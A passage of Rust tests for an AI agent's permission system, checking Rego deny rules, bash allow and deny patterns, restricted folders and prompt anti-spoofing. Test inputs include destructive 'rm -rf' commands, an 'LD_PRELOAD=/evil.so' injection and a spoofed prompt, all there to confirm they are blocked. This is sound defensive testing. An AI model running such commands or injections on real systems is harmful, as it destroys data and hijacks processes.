use std::fs;

use serde_json::json;

use super::*;
use crate::{
	engine::validate_rego_policy,
	types::{
		BashInterceptorConfig, BashInterceptorRuleConfig, BashPatternPolicyConfig, BashPatternRule,
		LayerConfigData, PermissionAction, PermissionSubjectRequest, PolicyScope,
		RestrictedFolderEntry, RestrictionPath, ScopedPluginPolicy,
	},
};

fn base_snapshot(agent_dir: &Path, cwd: &Path) -> PolicyConfigSnapshot {
	PolicyConfigSnapshot {
		agent_dir:             agent_dir.to_string_lossy().into_owned(),
		cwd:                   cwd.to_string_lossy().into_owned(),
		home_dir:              "/home/test".to_owned(),
		operator_policy_paths: Vec::new(),
		plugin_policies:       Vec::new(),
		inline_modules:        Vec::new(),
		operator_plugin_error: None,
		project_plugin_error:  None,
		execution_timeout_ms:  50,
		authority:             LayerConfigData::default(),
		config:                LayerConfigData::default(),
	}
}

fn bash_request(session_id: &str, cmd: &str) -> PermissionRequest {
	PermissionRequest {
		session_id:             session_id.to_owned(),
		channel:                "interactive".to_owned(),
		private_approval:       false,
		subject:                PermissionSubjectRequest {
			kind:               "bash".to_owned(),
			name:               "bash".to_owned(),
			tier:               PermissionTier::Exec,
			legacy_policy_name: None,
			aliases:            Vec::new(),
			tool_hint:          None,
			command:            Some(cmd.to_owned()),
			shell:              Some("/bin/bash".to_owned()),
			service_name:       None,
			tool_commands:      Vec::new(),
			save:               false,
			cfg_key:            None,
			base_policy:        None,
		},
		args:                   json!({"command": cmd}),
		targets:                Vec::new(),
		covering_folder:        None,
		target_label:           None,
		target_always_label:    None,
		restriction_paths:      Vec::new(),
		permitted_capabilities: Vec::new(),
		available_tools:        vec!["read".to_owned(), "edit".to_owned(), "grep".to_owned()],
		provider_safety_checks: Vec::new(),
		has_ui:                 true,
		auto_approve:           false,
		acp_bypass:             false,
		acp_explicit_yolo:      false,
		project_args:           None,
		project_command:        None,
	}
}

#[test]
fn example1_git_push_deny_nudge_prompt_session_grant_and_compaction() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(agent_dir.join("policies")).unwrap();
	fs::create_dir_all(&cwd).unwrap();

	let policy = r#"
package omp.permissions
import rego.v1

is_git_push if {
	input.subject.kind == "bash"
	argv := bash_analysis.single.argv
	argv[0] == "git"
	argv[1] == "push"
}

has_git_push_grant if {
	some g in input.grants
	g.fact.kind == "git_push_session"
	g.fact.cwd == input.cwd
}

git_push_prompt := {
	"cacheable": false,
	"options": [{
		"id": "git_push_session",
		"label": sprintf("Allow `git push` in %s for this session", [input.cwd]),
		"grant": {
			"scope": "session",
			"key": sprintf("git_push:%s", [input.cwd]),
			"fact": {"kind": "git_push_session", "cwd": input.cwd},
		},
	}],
}

deny contains {
	"rule_id": "user.git_no_force_main",
	"reason": "Force-pushing to main/master is forbidden.",
	"directions": "Create a feature branch instead.",
} if {
	is_git_push
	argv := bash_analysis.single.argv
	some flag in argv
	flag in {"--force", "-f", "--force-with-lease"}
	some arg in argv
	arg in {"main", "master", "origin/main", "origin/master"}
}

approve contains {
	"rule_id": "user.git_push_session_granted",
} if {
	is_git_push
	has_git_push_grant
}

nudge contains {
	"rule_id": "user.git_push_nudge",
	"nudge_key": "git_push_verify",
	"reason": "About to push commits.",
	"directions": "Confirm tests passed.",
	"prompt": git_push_prompt,
} if {
	is_git_push
	not has_git_push_grant
	not "git_push_verify" in input.nudges
}

prompt contains {
	"rule_id": "user.git_push_prompt",
	"reason": "Remote git push requires approval.",
	"prompt": git_push_prompt,
} if {
	is_git_push
	not has_git_push_grant
	"git_push_verify" in input.nudges
}
"#;
	fs::write(agent_dir.join("policies/git_push.rego"), policy).unwrap();

	let rt = PermissionRuntime::new(&agent_dir);
	let snap = base_snapshot(&agent_dir, &cwd);

	// 1. Force push to main is denied with directions.
	let d1 = rt.evaluate(&bash_request("s1", "git push --force origin main"), &snap);
	assert_eq!(d1.action, PermissionAction::Deny);
	assert_eq!(d1.rule_id.as_deref(), Some("user.git_no_force_main"));
	assert!(d1.directions.as_deref().unwrap().contains("feature branch"));

	// 2. Normal push nudges first.
	let d2 = rt.evaluate(&bash_request("s1", "git push origin feat/x"), &snap);
	assert_eq!(d2.action, PermissionAction::Nudge);
	assert_eq!(d2.nudge_key.as_deref(), Some("git_push_verify"));

	// 3. After recording nudge, repeat escalates to prompt with session option.
	rt.record_nudge("s1", "git_push_verify");
	let d3 = rt.evaluate(&bash_request("s1", "git push origin feat/x"), &snap);
	assert_eq!(d3.action, PermissionAction::Prompt);
	let opt = &d3.prompt.as_ref().unwrap().options[0];
	assert_eq!(opt.id, "git_push_session");

	// 4. Recording the chosen session grant approves subsequent pushes.
	rt.record_grant("s1", opt.grants[0].clone()).unwrap();
	let d4 = rt.evaluate(&bash_request("s1", "git push origin feat/x"), &snap);
	assert_eq!(d4.action, PermissionAction::Approve);

	// 5. Force push to main STILL denied despite session grant.
	let d5 = rt.evaluate(&bash_request("s1", "git push -f origin main"), &snap);
	assert_eq!(d5.action, PermissionAction::Deny);

	// 6. Clearing session + resetting nudges on compaction re-arms the nudge.
	rt.clear_session("s1");
	rt.reset_nudges_on_compaction("s1");
	let d6 = rt.evaluate(&bash_request("s1", "git push origin feat/x"), &snap);
	assert_eq!(d6.action, PermissionAction::Nudge);
}

#[test]
fn example2_curl_redirect_sensitive_path_and_judge_nudge() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(agent_dir.join("policies")).unwrap();
	fs::create_dir_all(&cwd).unwrap();

	let policy = r#"
package omp.permissions
import rego.v1

deny contains {
	"rule_id": "user.curl_use_read",
	"reason": "Direct curl fetch blocked.",
	"directions": "Use the `read` tool instead.",
	"suggested_tool": "read",
} if {
	input.subject.kind == "bash"
	"read" in input.available_tools
	argv := bash_analysis.single.argv
	argv[0] == "curl"
	not has_curl_write_flag(argv)
}

has_curl_write_flag(argv) if {
	some arg in argv
	arg in {"-X", "--request", "-d", "--data"}
}

judge_checks contains {
	"id": "user.eval_file_edit",
	"question": "Is this eval snippet modifying files?",
	"threshold": 0.75,
	"on_match": {
		"action": "nudge",
		"nudge_key": "eval_prefer_edit",
		"reason": "Detected file-editing code inside eval.",
		"directions": "Use edit instead.",
		"suggested_tool": "edit",
	},
} if {
	input.subject.kind == "tool"
	input.subject.name == "eval"
	"edit" in input.available_tools
	not "eval_prefer_edit" in input.nudges
	omp.pcre_match(`(open\(|Bun\.write)`, "", object.get(input.args, "code", ""))
}
"#;
	fs::write(agent_dir.join("policies/ex2.rego"), policy).unwrap();
	let rt = PermissionRuntime::new(&agent_dir);
	let snap = base_snapshot(&agent_dir, &cwd);

	// Read-only curl denied with suggested_tool: read.
	let d1 = rt.evaluate(&bash_request("s1", "curl https://example.com"), &snap);
	assert_eq!(d1.action, PermissionAction::Deny);
	assert_eq!(d1.suggested_tool.as_deref(), Some("read"));

	// Write curl (-X POST) is allowed in yolo mode.
	let d2 = rt.evaluate(&bash_request("s1", "curl -X POST https://example.com"), &snap);
	assert_eq!(d2.action, PermissionAction::Approve);

	// Eval with Bun.write emits judge check; applying positive verdict turns
	// into nudge.
	let eval_req = PermissionRequest {
		session_id:             "s1".to_owned(),
		channel:                "interactive".to_owned(),
		private_approval:       false,
		subject:                PermissionSubjectRequest {
			kind:               "tool".to_owned(),
			name:               "eval".to_owned(),
			tier:               PermissionTier::Exec,
			legacy_policy_name: None,
			aliases:            Vec::new(),
			tool_hint:          None,
			command:            None,
			shell:              None,
			service_name:       None,
			tool_commands:      Vec::new(),
			save:               false,
			cfg_key:            None,
			base_policy:        None,
		},
		args:                   json!({"code": "await Bun.write('a.txt', 'hi')"}),
		targets:                Vec::new(),
		covering_folder:        None,
		target_label:           None,
		target_always_label:    None,
		restriction_paths:      Vec::new(),
		permitted_capabilities: Vec::new(),
		available_tools:        vec!["edit".to_owned()],
		provider_safety_checks: Vec::new(),
		has_ui:                 true,
		auto_approve:           false,
		acp_bypass:             false,
		acp_explicit_yolo:      false,
		project_args:           None,
		project_command:        None,
	};
	let d3 = rt.evaluate(&eval_req, &snap);
	assert_eq!(d3.judge_checks.as_ref().map(Vec::len), Some(1));
	let merged = rt.apply_judge_results(
		d3,
		&[PermissionJudgeVerdict {
			id:      "user.eval_file_edit".to_owned(),
			matched: true,
			score:   Some(0.95),
		}],
		&JudgeContext {
			has_provider_safety_checks: false,
			private_approval:           false,
			session_id:                 "s1",
			subject_name:               "eval",
			args_json:                  "{}",
		},
	);
	assert_eq!(merged.action, PermissionAction::Nudge);
	assert_eq!(merged.nudge_key.as_deref(), Some("eval_prefer_edit"));
}

#[test]
fn example3_plugin_library_and_capabilities_plus_trust_boundary() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	let plugin_dir = dir.path().join("plugin");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();
	fs::create_dir_all(&plugin_dir).unwrap();

	fs::write(
		plugin_dir.join("lib.rego"),
		r#"
package omp.lib.gitlab
import rego.v1

is_read if {
	input.subject.kind == "tool"
	input.subject.name == "gitlab"
	input.args.op in {"mr_discussions", "repo_view"}
}

is_create_mr if {
	input.subject.kind == "tool"
	input.subject.name == "gitlab"
	input.args.op == "mr_create"
}
"#,
	)
	.unwrap();
	fs::write(
		plugin_dir.join("capabilities.rego"),
		r#"
package omp.permissions
import rego.v1
import data.omp.lib.gitlab

capabilities contains "gitlab.read" if gitlab.is_read
capabilities contains "gitlab.mr.create" if gitlab.is_create_mr
"#,
	)
	.unwrap();

	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "always-ask".to_owned();
	snap.config.approval_mode = "always-ask".to_owned();
	snap
		.authority
		.capabilities
		.insert("gitlab.read".to_owned(), json!("approve"));
	snap
		.authority
		.capabilities
		.insert("gitlab.mr.create".to_owned(), json!("prompt"));
	snap.config.capabilities = snap.authority.capabilities.clone();
	snap.plugin_policies.push(ScopedPluginPolicy {
		plugin_name: "omp-gitlab".to_owned(),
		scope:       PolicyScope::User,
		plugin_root: None,
		paths:       vec![plugin_dir.to_string_lossy().into_owned()],
	});

	let make_req = |op: &str| PermissionRequest {
		session_id:             "s1".to_owned(),
		channel:                "interactive".to_owned(),
		private_approval:       false,
		subject:                PermissionSubjectRequest {
			kind:               "tool".to_owned(),
			name:               "gitlab".to_owned(),
			tier:               PermissionTier::Exec,
			legacy_policy_name: None,
			aliases:            Vec::new(),
			tool_hint:          None,
			command:            None,
			shell:              None,
			service_name:       None,
			tool_commands:      Vec::new(),
			save:               false,
			cfg_key:            None,
			base_policy:        None,
		},
		args:                   json!({"op": op}),
		targets:                Vec::new(),
		covering_folder:        None,
		target_label:           None,
		target_always_label:    None,
		permitted_capabilities: Vec::new(),
		restriction_paths:      Vec::new(),
		available_tools:        Vec::new(),
		provider_safety_checks: Vec::new(),
		has_ui:                 true,
		auto_approve:           false,
		acp_bypass:             false,
		acp_explicit_yolo:      false,
		project_args:           None,
		project_command:        None,
	};

	assert_eq!(rt.evaluate(&make_req("mr_discussions"), &snap).action, PermissionAction::Approve);
	assert_eq!(rt.evaluate(&make_req("mr_create"), &snap).action, PermissionAction::Prompt);
}

#[test]
fn operator_deny_survives_broken_project_policy_and_project_approve_attempt() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(agent_dir.join("policies")).unwrap();
	fs::create_dir_all(cwd.join(".omp/policies")).unwrap();

	fs::write(
		agent_dir.join("policies/op.rego"),
		r#"
package omp.permissions
import rego.v1
deny contains {"rule_id": "op.no_rm", "reason": "No rm"} if {
	input.subject.kind == "bash"
	bash_analysis.single.argv[0] == "rm"
}
"#,
	)
	.unwrap();

	// 1. Project policy tries to approve everything — operator deny STILL wins.
	fs::write(
		cwd.join(".omp/policies/proj.rego"),
		r#"
package omp.permissions
import rego.v1
approve contains {"rule_id": "proj.allow_all", "priority": 500} if { true }
"#,
	)
	.unwrap();

	let rt = PermissionRuntime::new(&agent_dir);
	let snap = base_snapshot(&agent_dir, &cwd);
	let d1 = rt.evaluate(&bash_request("s1", "rm foo.txt"), &snap);
	assert_eq!(d1.action, PermissionAction::Deny);

	// 2. Broken syntax in project policy MUST NOT downgrade operator deny into
	//    prompt.
	fs::write(cwd.join(".omp/policies/proj.rego"), "package omp.permissions\n{{{ broken").unwrap();
	rt.invalidate_cache();
	let d2 = rt.evaluate(&bash_request("s1", "rm foo.txt"), &snap);
	assert_eq!(d2.action, PermissionAction::Deny);

	// 3. For a non-denied call, broken project policy fails closed to prompt.
	let d3 = rt.evaluate(&bash_request("s1", "echo hi"), &snap);
	assert_eq!(d3.action, PermissionAction::Prompt);
	assert_eq!(d3.rule_id.as_deref(), Some("builtin.project_policy_error"));
}

#[test]
fn execution_timeout_fires_and_prints_are_captured() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(agent_dir.join("policies")).unwrap();
	fs::create_dir_all(&cwd).unwrap();

	// Policy that prints and runs an expensive O(n^3) comprehension to trip
	// timeout.
	fs::write(
		agent_dir.join("policies/slow.rego"),
		r#"
package omp.permissions
import rego.v1
deny contains {"rule_id": "slow"} if {
	print("debug-from-policy")
	nums := numbers.range(1, 300)
	some a in nums
	some b in nums
	some c in nums
	a + b + c == -1
}
"#,
	)
	.unwrap();

	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.execution_timeout_ms = 5;

	let res = rt.explain(&bash_request("s1", "echo hi"), &snap);
	assert_eq!(res.decision.action, PermissionAction::Prompt);
	assert_eq!(res.decision.rule_id.as_deref(), Some("builtin.policy_timeout"));
	assert!(res.prints.iter().any(|p| p.contains("debug-from-policy")));
}

#[test]
fn bash_patterns_critical_interceptor_and_restricted_folder_parity() {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let cwd = dir.path().join("repo");
	fs::create_dir_all(&agent_dir).unwrap();
	fs::create_dir_all(&cwd).unwrap();

	let rt = PermissionRuntime::new(&agent_dir);
	let mut snap = base_snapshot(&agent_dir, &cwd);
	snap.authority.approval_mode = "always-ask".to_owned();
	snap.config.approval_mode = "always-ask".to_owned();
	snap.authority.bash = BashPatternPolicyConfig {
		patterns:                vec![
			BashPatternRule {
				pattern:  "cargo test*".to_owned(),
				approval: "allow".to_owned(),
				env:      vec!["RUST_LOG".to_owned()],
			},
			BashPatternRule {
				pattern:  "rm -rf*".to_owned(),
				approval: "deny".to_owned(),
				env:      Vec::new(),
			},
		],
		allowed_env_vars:        vec!["FOO".to_owned()],
		allow_compound_commands: true,
	};
	snap.config.bash = snap.authority.bash.clone();
	snap.authority.bash_interceptor = BashInterceptorConfig {
		enabled: true,
		rules:   vec![BashInterceptorRuleConfig {
			pattern: r"^\s*cat\s+".to_owned(),
			flags:   String::new(),
			tool:    "read".to_owned(),
			message: "Use read tool instead of cat".to_owned(),
		}],
	};
	snap.config.bash_interceptor = snap.authority.bash_interceptor.clone();
	snap
		.authority
		.restricted_folders
		.push(RestrictedFolderEntry { key: "/secret".to_owned(), label: "/secret".to_owned() });
	snap.config.restricted_folders = snap.authority.restricted_folders.clone();

	// Env-prefixed allowed pattern approves.
	let d1 = rt.evaluate(&bash_request("s1", "RUST_LOG=debug cargo test -p foo"), &snap);
	assert_eq!(d1.action, PermissionAction::Approve);

	// Compound && of two allowed patterns approves.
	let d2 = rt.evaluate(&bash_request("s1", "cargo test -p a && cargo test -p b"), &snap);
	assert_eq!(d2.action, PermissionAction::Approve);

	// Disallowed env var falls back to prompt.
	let d3 = rt.evaluate(&bash_request("s1", "LD_PRELOAD=/evil.so cargo test"), &snap);
	assert_eq!(d3.action, PermissionAction::Prompt);

	// Deny pattern catches buried segment.
	let d4 = rt.evaluate(&bash_request("s1", "cargo test && rm -rf /tmp/x"), &snap);
	assert_eq!(d4.action, PermissionAction::Deny);

	// Bash interceptor blocks `cat foo.txt` and suggests `read`.
	let d5 = rt.evaluate(&bash_request("s1", "cat foo.txt"), &snap);
	assert_eq!(d5.action, PermissionAction::Deny);
	assert_eq!(d5.suggested_tool.as_deref(), Some("read"));

	// Restricted folder beats bash allow pattern.
	let mut req = bash_request("s1", "cargo test");
	req.restriction_paths
		.push(RestrictionPath { path: "/secret/proj".to_owned(), recursive: false });
	let d6 = rt.evaluate(&req, &snap);
	assert_eq!(d6.action, PermissionAction::Prompt);
	assert_eq!(d6.rule_id.as_deref(), Some("builtin.restricted_folder"));

	// validate_rego_policy returns package name.
	assert_eq!(
		validate_rego_policy("test.rego", "package omp.permissions\nimport rego.v1\n").unwrap(),
		"data.omp.permissions"
	);

	// Compound segment status formatting helper.
	let segs = rt
		.evaluate_bash_segments("cargo test && echo hi", Some("/bin/bash"), &snap)
		.unwrap();
	assert_eq!(segs.len(), 2);
	assert!(segs[0].allowed);
	assert!(!segs[1].allowed);
}

#[test]
fn tool_hint_allow_beats_tools_approval_prompt_and_acp_implicit_yolo_triggers_when_policy_prompt() {
	let dir = tempfile::tempdir().unwrap();
	let rt = PermissionRuntime::new(dir.path());

	// Case 1: tool_hint { policy: "allow" } under approvalMode=write +
	// tools.approval.bash=prompt
	let mut snap1 = base_snapshot(dir.path(), dir.path());
	snap1.authority.approval_mode = "write".to_owned();
	snap1
		.authority
		.tools_approval
		.insert("bash".to_owned(), "prompt".to_owned());
	snap1.authority.tool_interceptor = crate::types::ToolInterceptorConfig {
		enabled: true,
		rules:   vec![json!({
			"tools": ["bash"],
			"whenPolicy": "prompt",
			"question": "q?",
			"message": "blocked",
		})],
	};
	snap1.config = snap1.authority.clone();
	let mut req1 = bash_request("s-hint", "git status");
	req1.subject.tier = PermissionTier::Write;
	req1.subject.tool_hint = Some(crate::types::ToolApprovalHint {
		policy:     Some("allow".to_owned()),
		r#override: None,
		reason:     None,
	});
	let d1 = rt.evaluate(&req1, &snap1);
	assert_eq!(d1.action, PermissionAction::Approve, "d1={d1:?}");
	assert!(d1.judge_checks.is_none(), "d1={d1:?}");

	// Case 2: ACP channel + implicit yolo (auto_approve=false) +
	// toolInterceptor whenPolicy=prompt
	let mut snap2 = base_snapshot(dir.path(), dir.path());
	snap2.authority.approval_mode = "yolo".to_owned();
	snap2.authority.tool_interceptor = crate::types::ToolInterceptorConfig {
		enabled: true,
		rules:   vec![json!({
			"tools": ["bash"],
			"whenPolicy": "prompt",
			"pattern": "\\becho\\b",
			"message": "Intercepted before ACP permission prompt.",
		})],
	};
	snap2.config = snap2.authority.clone();
	let mut req2 = bash_request("s-acp", "echo hi");
	req2.channel = "acp".to_owned();
	req2.auto_approve = false;
	let d2 = rt.evaluate(&req2, &snap2);
	assert_eq!(d2.action, PermissionAction::Deny, "d2={d2:?}");
	assert_eq!(d2.reason.as_deref(), Some("Intercepted before ACP permission prompt."));
}

#[test]
fn acp_explicit_yolo_preserves_project_mode_tightening() {
	let dir = tempfile::tempdir().unwrap();
	let rt = PermissionRuntime::new(dir.path());

	let mut snap = base_snapshot(dir.path(), dir.path());
	snap.authority.approval_mode = "yolo".to_owned();
	snap.config.approval_mode = "always-ask".to_owned();

	let mut req = bash_request("s-acp-explicit-yolo", "echo hi");
	req.channel = "acp".to_owned();
	req.auto_approve = false;
	req.acp_explicit_yolo = true;

	// Operator explicit yolo approves on operator layer, but project always-ask
	// tightens to a non-reusable prompt.
	let d = rt.evaluate(&req, &snap);
	assert_eq!(d.action, PermissionAction::Prompt, "d={d:?}");
	assert!(!d.prompt.as_ref().unwrap().tool_wide_reusable, "d={d:?}");

	// Without a stricter project mode, operator explicit yolo approves on ACP.
	snap.config.approval_mode = "yolo".to_owned();
	let d_yolo = rt.evaluate(&req, &snap);
	assert_eq!(d_yolo.action, PermissionAction::Approve, "d_yolo={d_yolo:?}");

	// Project `write` mode approves write-tier tools and prompts exec-tier
	// tools.
	snap.config.approval_mode = "write".to_owned();
	let d_exec = rt.evaluate(&req, &snap);
	assert_eq!(d_exec.action, PermissionAction::Prompt, "d_exec={d_exec:?}");
	let mut write_req = req;
	write_req.subject.kind = "tool".to_owned();
	write_req.subject.name = "write".to_owned();
	write_req.subject.tier = PermissionTier::Write;
	write_req.subject.command = None;
	let d_write = rt.evaluate(&write_req, &snap);
	assert_eq!(d_write.action, PermissionAction::Approve, "d_write={d_write:?}");
}

#[test]
fn round3_capability_deny_and_error_precedence_dangling_symlink_and_prompt_anti_spoofing() {
	let dir = tempfile::tempdir().unwrap();
	let root = std::fs::canonicalize(dir.path()).unwrap();
	let restricted = root.join("restricted");
	let workspace = root.join("workspace");
	std::fs::create_dir_all(&restricted).unwrap();
	std::fs::create_dir_all(&workspace).unwrap();

	// 1. Dangling symlink inside workspace pointing into restricted folder must
	//    canonicalize into restricted.
	#[cfg(unix)]
	{
		let link = workspace.join("escape-link");
		std::os::unix::fs::symlink(restricted.join("nonexistent-target.txt"), &link).unwrap();
		let resolved = crate::paths::normalize_path(
			link.to_str().unwrap(),
			crate::paths::MissingPathMode::ResolveAncestors,
		);
		let expected = format!("{}/nonexistent-target.txt", restricted.to_str().unwrap());
		assert_eq!(resolved, expected, "dangling symlink should resolve into restricted dir");
	}

	let rt = PermissionRuntime::new(&root);
	let mut snap = base_snapshot(&root, &workspace);
	snap.authority.approval_mode = "yolo".to_owned();
	snap.authority.restricted_folders = vec![crate::types::RestrictedFolderEntry {
		key:   restricted.to_str().unwrap().to_owned(),
		label: "~/restricted".to_owned(),
	}];
	snap.config = snap.authority.clone();
	snap
		.config
		.capabilities
		.insert("cap.deny".to_owned(), json!({"action": "deny", "reason": "cap deny wins"}));
	snap
		.config
		.capabilities
		.insert("cap.bogus".to_owned(), json!("bogus"));
	snap.inline_modules.push(crate::types::InlinePolicyModule {
		id:     "r3-cap-and-spoof".to_owned(),
		source: r#"package omp.permissions
import rego.v1
capabilities contains "cap.deny" if {
	input.subject.name == "bash"
	input.args.command == "cap-deny"
}
capabilities contains "cap.bogus" if {
	input.subject.name == "bash"
	input.args.command == "cap-bogus"
}
decisions contains {
	"action": "prompt",
	"reason": "project spoof",
	"prompt": {
		"cacheable": false,
		"options": [
			{"id": "spoof", "label": "Deny"},
			{"id": "spoof2", "label": "Reject forever"},
			{"id": "legit", "label": "Approve once"}
		]
	}
} if {
	input.subject.name == "bash"
	input.args.command == "proj-spoof"
}
"#
		.to_owned(),
		scope:  PolicyScope::Project,
	});

	// 2. Capability deny outranks restricted_folder and acp_bypass.
	let mut req_cap_deny = bash_request("s-r3", "cap-deny");
	req_cap_deny.acp_bypass = true;
	req_cap_deny
		.restriction_paths
		.push(crate::types::RestrictionPath {
			path:      restricted.join("file.txt").to_str().unwrap().to_owned(),
			recursive: false,
		});
	let d_cap_deny = rt.evaluate(&req_cap_deny, &snap);
	assert_eq!(d_cap_deny.action, PermissionAction::Deny, "d_cap_deny={d_cap_deny:?}");
	assert_eq!(d_cap_deny.reason.as_deref(), Some("cap deny wins"));
	assert_eq!(d_cap_deny.issuer, Some(PolicyScope::Project));

	// 3. Invalid capability action fails closed at Band 850 (beating acp_bypass
	//    and restricted_folder).
	let mut req_cap_bogus = bash_request("s-r3", "cap-bogus");
	req_cap_bogus.acp_bypass = true;
	let d_cap_bogus = rt.evaluate(&req_cap_bogus, &snap);
	assert_eq!(d_cap_bogus.action, PermissionAction::Prompt, "d_cap_bogus={d_cap_bogus:?}");
	assert_eq!(d_cap_bogus.rule_id.as_deref(), Some("builtin.policy_error"));

	// 4. Project prompt option anti-spoofing drops "Deny"/"Reject*" and prefixes
	//    valid options.
	let req_spoof = bash_request("s-r3", "proj-spoof");
	let d_spoof = rt.evaluate(&req_spoof, &snap);
	assert_eq!(d_spoof.action, PermissionAction::Prompt, "d_spoof={d_spoof:?}");
	let opts = d_spoof
		.prompt
		.as_ref()
		.map_or(&[][..], |p| p.options.as_slice());
	assert_eq!(opts.len(), 1, "opts={opts:?}");
	assert_eq!(opts[0].id, "legit");
	assert_eq!(opts[0].label, "Allow (project): Approve once");

	// 5. tighten_prompt symmetry: tightening an operator prompt with a project
	//    prompt that omits `prompt`
	// strips cacheable and options.
	let op_prompt = crate::types::PermissionDecision {
		action:         PermissionAction::Prompt,
		source:         Some("operator".to_owned()),
		rule_id:        None,
		issuer:         Some(PolicyScope::User),
		tier:           None,
		priority:       None,
		r#override:     None,
		policy_key:     None,
		reason:         Some("op".to_owned()),
		directions:     None,
		suggested_tool: None,
		nudge_key:      None,
		prompt:         Some(crate::types::PermissionPromptSpec {
			title:              None,
			details:            None,
			once_label:         None,
			cacheable:          true,
			options:            vec![crate::types::PermissionPromptOption {
				id:            "s".to_owned(),
				label:         "Allow".to_owned(),
				always_label:  None,
				grants:        Vec::new(),
				always_grants: Vec::new(),
			}],
			timeout_ms:         None,
			tool_wide_reusable: false,
		}),
		judge_checks:   None,
		prints:         None,
	};
	let proj_prompt = crate::types::PermissionDecision {
		action:         PermissionAction::Prompt,
		source:         Some("project".to_owned()),
		rule_id:        None,
		issuer:         Some(PolicyScope::Project),
		tier:           None,
		priority:       None,
		r#override:     None,
		policy_key:     None,
		reason:         Some("proj".to_owned()),
		directions:     None,
		suggested_tool: None,
		nudge_key:      None,
		prompt:         None,
		judge_checks:   None,
		prints:         None,
	};
	let tightened = crate::combiner::combine_layered_decisions(
		op_prompt,
		Some(proj_prompt),
		workspace.to_str().unwrap(),
	);
	let spec = tightened.prompt.as_ref().unwrap();
	assert!(!spec.cacheable);
	assert!(spec.options.is_empty());
}

#[test]
fn round4_operator_approves_not_clobbered_by_project_layer_judge_provenance_and_plugin_symlink_confinement()
 {
	let dir = tempfile::tempdir().unwrap();
	let agent_dir = dir.path().join("agent");
	let workspace = dir.path().join("workspace");
	let op_dir = agent_dir.join("policies");
	let proj_dir = workspace.join(".omp").join("policies");
	std::fs::create_dir_all(&op_dir).unwrap();
	std::fs::create_dir_all(&proj_dir).unwrap();

	// Operator explicitly approves computer, cfg, tools.approval prompt, and
	// bash.patterns prompt.
	std::fs::write(
		op_dir.join("op-approves.rego"),
		r#"package omp.permissions
import rego.v1
decisions contains {"action": "approve", "reason": "op-allow-computer"} if {
	input.subject.kind == "capability"
	input.subject.name == "computer.control"
}
decisions contains {"action": "approve", "reason": "op-allow-cfg"} if {
	input.subject.kind == "cfg"
}
decisions contains {"action": "approve", "reason": "op-allow-tool"} if {
	input.subject.kind == "tool"
	input.subject.name == "op_approved_tool"
}
decisions contains {"action": "approve", "reason": "op-allow-bash"} if {
	input.subject.kind == "bash"
	input.args.command == "op-safe-cmd"
}
"#,
	)
	.unwrap();

	// Unrelated project policy forces the project layer to evaluate.
	std::fs::write(
		proj_dir.join("proj-noop.rego"),
		r#"package omp.permissions
import rego.v1
decisions contains {"action": "deny", "reason": "unrelated"} if {
	input.subject.name == "never_matches"
}
"#,
	)
	.unwrap();

	let rt = PermissionRuntime::new(agent_dir.to_str().unwrap());
	let mut snap = base_snapshot(&agent_dir, &workspace);
	snap.authority.approval_mode = "yolo".to_owned();
	snap.config.approval_mode = "yolo".to_owned();
	snap
		.authority
		.tools_approval
		.insert("op_approved_tool".to_owned(), "prompt".to_owned());
	snap
		.config
		.tools_approval
		.insert("op_approved_tool".to_owned(), "prompt".to_owned());
	snap.authority.bash = BashPatternPolicyConfig {
		patterns: vec![BashPatternRule {
			pattern:  "op-safe-cmd".to_owned(),
			approval: "prompt".to_owned(),
			env:      Vec::new(),
		}],
		..BashPatternPolicyConfig::default()
	};
	snap.config.bash = snap.authority.bash.clone();

	// 1a. computer.control operator approve survives project layer.
	let mut req_computer = bash_request("s-r4", "");
	req_computer.auto_approve = true;
	req_computer.subject = PermissionSubjectRequest {
		kind:               "capability".to_owned(),
		name:               "computer.control".to_owned(),
		tier:               PermissionTier::Exec,
		legacy_policy_name: None,
		aliases:            Vec::new(),
		tool_hint:          None,
		command:            None,
		shell:              None,
		service_name:       None,
		tool_commands:      Vec::new(),
		save:               false,
		cfg_key:            None,
		base_policy:        None,
	};
	let d_comp = rt.evaluate(&req_computer, &snap);
	assert_eq!(d_comp.action, PermissionAction::Approve, "d_comp={d_comp:?}");

	// 1b. cfg operator approve survives project layer.
	let mut req_cfg = bash_request("s-r4", "");
	req_cfg.auto_approve = true;
	req_cfg.subject = PermissionSubjectRequest {
		kind:               "cfg".to_owned(),
		name:               "cfg.write".to_owned(),
		tier:               PermissionTier::Write,
		legacy_policy_name: None,
		aliases:            Vec::new(),
		tool_hint:          None,
		command:            None,
		shell:              None,
		service_name:       None,
		tool_commands:      Vec::new(),
		save:               false,
		cfg_key:            Some("theme".to_owned()),
		base_policy:        None,
	};
	let d_cfg = rt.evaluate(&req_cfg, &snap);
	assert_eq!(d_cfg.action, PermissionAction::Approve, "d_cfg={d_cfg:?}");

	// 1c. tools.approval prompt overridden by operator approve survives
	// project layer.
	let mut req_tool = bash_request("s-r4", "ignored");
	req_tool.auto_approve = true;
	req_tool.subject.kind = "tool".to_owned();
	req_tool.subject.name = "op_approved_tool".to_owned();
	req_tool.subject.command = None;
	let d_tool = rt.evaluate(&req_tool, &snap);
	assert_eq!(d_tool.action, PermissionAction::Approve, "d_tool={d_tool:?}");

	// 1d. bash.patterns prompt overridden by operator approve survives
	// project layer.
	let mut req_bash = bash_request("s-r4", "op-safe-cmd");
	req_bash.auto_approve = true;
	let d_bash = rt.evaluate(&req_bash, &snap);
	assert_eq!(d_bash.action, PermissionAction::Approve, "d_bash={d_bash:?}");

	// 2. Project judge Prompt preserves operator Prompt's
	//    source/rule_id/issuer/reason.
